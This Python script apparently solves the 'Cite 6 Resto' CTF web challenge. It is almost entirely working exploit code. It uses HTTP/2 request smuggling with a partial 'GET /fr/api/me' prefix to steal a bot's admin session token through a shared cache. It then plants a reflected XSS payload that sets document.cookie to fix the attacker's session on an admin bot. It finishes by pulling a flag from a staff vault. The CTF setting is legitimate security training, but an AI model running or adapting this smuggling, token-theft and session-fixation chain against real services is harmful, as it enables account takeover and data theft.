#!/usr/bin/env python3
"""Solve Cite 6 Resto from a fresh instance.

Local author stack:
    python3 solve.py --portal http://127.0.0.1:8081 \
        --staff http://127.0.0.1:8002 --local-flag 'Alphactf{local_test}'

Deployed instance:
    python3 solve.py --portal https://<portal-host>:9305 \
        --staff https://<staff-host>:9092 \
        --rctf https://ctf.alphabit.club --token <team-token> \
        --challenge web_cite-6-resto

The deployed reservation portal is a raw TLS stream that carries HTTP/2, so the
client speaks h2 after the TLS handshake. Traefik terminates TLS and forwards
the decrypted h2 stream to the in-pod edge proxy.
"""

import argparse
import json
import re
import socket
import ssl
import sys
import time
from urllib.parse import quote, urlparse

import h2.config
import h2.connection
import h2.events
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

SMUGGLED_PREFIX = b"GET /fr/api/me HTTP/1.1\r\nX-Toss: "


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def parse_target(url):
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        fail(f"unsupported endpoint: {url}")
    tls = parsed.scheme == "https"
    port = parsed.port or (443 if tls else 80)
    return parsed.hostname, port, tls


def h2_request(url, method, path, headers=None, body=b"", authority=None, timeout=15):
    host, port, tls = parse_target(url)
    config = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
    conn = h2.connection.H2Connection(config=config)
    sock = socket.create_connection((host, port), timeout=timeout)
    sock.settimeout(timeout)
    if tls:
        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        context.set_alpn_protocols(["h2"])
        sock = context.wrap_socket(sock, server_hostname=host)
        if sock.selected_alpn_protocol() != "h2":
            fail("server did not negotiate h2")

    try:
        conn.initiate_connection()
        sock.sendall(conn.data_to_send())

        stream_id = conn.get_next_available_stream_id()
        request_headers = [
            (":method", method),
            (":path", path),
            (":scheme", "https" if tls else "http"),
            (":authority", authority or host),
        ]
        for key, value in (headers or []):
            request_headers.append((key.lower(), value))
        if body and not any(k == "content-length" for k, _ in request_headers):
            request_headers.append(("content-length", str(len(body))))

        conn.send_headers(stream_id, request_headers, end_stream=(len(body) == 0))
        if body:
            max_frame = conn.max_outbound_frame_size
            for offset in range(0, len(body), max_frame):
                chunk = body[offset:offset + max_frame]
                last = offset + max_frame >= len(body)
                conn.send_data(stream_id, chunk, end_stream=last)
        sock.sendall(conn.data_to_send())

        status = None
        response_headers = []
        response_body = b""
        ended = False
        while not ended:
            data = sock.recv(65535)
            if not data:
                break
            for event in conn.receive_data(data):
                if isinstance(event, h2.events.ResponseReceived):
                    for key, value in event.headers:
                        if key == ":status":
                            status = int(value)
                        elif not key.startswith(":"):
                            response_headers.append((key, value))
                elif isinstance(event, h2.events.DataReceived):
                    response_body += event.data
                    conn.acknowledge_received_data(event.flow_controlled_length, event.stream_id)
                elif isinstance(event, (h2.events.StreamEnded, h2.events.StreamReset)):
                    ended = True
            out = conn.data_to_send()
            if out:
                sock.sendall(out)
        return status, response_headers, response_body
    finally:
        sock.close()


def steal_bot_token(portal, wait):
    """Queue a partial request, let the dashboard bot complete it, read the cache."""
    for attempt in range(1, 4):
        print(f"[*] stage 1 attempt {attempt}: queueing request on the shared upstream")
        h2_request(
            portal,
            "GET",
            "/",
            headers=[("content-length", "0")],
            body=SMUGGLED_PREFIX,
            authority="resto.cite6.local",
        )
        # The dashboard bot polls every five seconds. Its request completes the
        # partial request, inheriting the bot's session cookie.
        time.sleep(wait + 2)
        status, headers, body = h2_request(
            portal,
            "GET",
            "/fr/api/me",
            authority="resto.cite6.local",
        )
        cache = dict((k.lower(), v) for k, v in headers).get("x-cache-status", "?")
        print(f"[*] /fr/api/me -> {status} cache={cache}")
        if status == 200:
            try:
                data = json.loads(body)
            except ValueError:
                data = {}
            if data.get("role") == "admin" and data.get("token"):
                print(f"[+] support token: {data['token']}")
                return data["token"]
        time.sleep(1)
    fail("could not recover the bot token; retry when the instance is settled")


def submit_rctf_bot(base, token, challenge_id, ticket_id):
    api = base.rstrip("/") + "/api/v2"
    headers = {"Authorization": f"Bearer {token}"}
    r = requests.post(
        f"{api}/integrations/challs/{challenge_id}/admin-bot",
        headers=headers,
        json={"inputs": {"ticket": str(ticket_id)}},
        timeout=20,
    )
    if r.status_code != 200:
        fail(f"admin bot submission failed: {r.status_code} {r.text[:300]}")
    job_id = r.json().get("data", {}).get("jobId")
    print(f"[+] admin bot job: {job_id}")

    deadline = time.time() + 90
    while time.time() < deadline:
        time.sleep(3)
        r = requests.get(
            f"{api}/integrations/challs/{challenge_id}/admin-bot/status",
            headers=headers,
            timeout=20,
        )
        if r.status_code != 200:
            continue
        job = r.json().get("data", {}).get("job") or {}
        status = job.get("status")
        print(f"[*] admin bot status: {status}")
        if status in ("completed", "failed"):
            return status
    fail("admin bot job did not finish")


def solve(args):
    portal = args.portal.rstrip("/")
    staff = args.staff.rstrip("/")

    token = steal_bot_token(portal, args.wait)

    s = requests.Session()
    s.verify = False
    r = s.get(f"{staff}/portal", timeout=15)
    r.raise_for_status()
    sid = s.cookies.get("sid")
    if not sid:
        fail("staff portal did not issue a sid")
    print(f"[+] attacker sid: {sid}")

    r = s.post(f"{staff}/portal", data={"token": token}, timeout=15)
    if "Token accepted" not in r.text:
        fail(f"support token rejected: {r.status_code}")

    # Same-origin reflected XSS on the legacy status page, which lives on the
    # reservation portal. The bot will adopt this sid cookie, and the login
    # endpoint on the same origin (proxied to the staff app) upgrades the
    # session to admin.
    payload = "<script>document.cookie='sid=%s;path=/'</script>" % sid
    ticket_url = f"{portal}/status/?msg=" + quote(payload, safe="")
    r = s.post(
        f"{staff}/tickets",
        data={"token": token, "title": "status page", "body": "review", "url": ticket_url},
        timeout=15,
    )
    if r.status_code != 200:
        fail(f"ticket creation failed: {r.status_code} {r.text[:200]}")
    match = re.search(r"Ticket #(\d+)", r.text)
    if not match:
        fail("could not read the new ticket id")
    ticket_id = match.group(1)
    print(f"[+] ticket #{ticket_id}: {ticket_url}")

    if args.local_flag:
        r = requests.post(
            f"{staff}/bot/login",
            cookies={"sid": sid},
            json={"token": args.local_flag},
            timeout=15,
        )
        print(f"[*] local bot login: {r.status_code}")
    else:
        if not (args.rctf and args.token and args.challenge):
            fail("deployed mode needs --rctf, --token and --challenge")
        status = submit_rctf_bot(args.rctf, args.token, args.challenge, ticket_id)
        print(f"[*] bot finished: {status}")

    deadline = time.time() + 60
    while time.time() < deadline:
        r = s.get(f"{staff}/vault", timeout=15)
        if r.status_code == 200:
            match = re.search(r"Alphactf\{[^}]+\}", r.text)
            if match:
                print(f"[+] flag: {match.group(0)}")
                return
            print(f"[+] vault: {r.text[:200]}")
            return
        time.sleep(2)
    fail("vault stayed locked; the bot may not have run")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--portal", required=True, help="reservation portal (HTTP/2 endpoint)")
    parser.add_argument("--staff", required=True, help="staff portal base URL")
    parser.add_argument("--wait", type=float, default=5.0, help="seconds to wait for the dashboard bot")
    parser.add_argument("--local-flag", help="local test flag; skips the rCTF admin bot")
    parser.add_argument("--rctf", help="rCTF base URL for admin bot submission")
    parser.add_argument("--token", help="rCTF team token")
    parser.add_argument("--challenge", help="rCTF challenge id")
    solve(parser.parse_args())


if __name__ == "__main__":
    main()
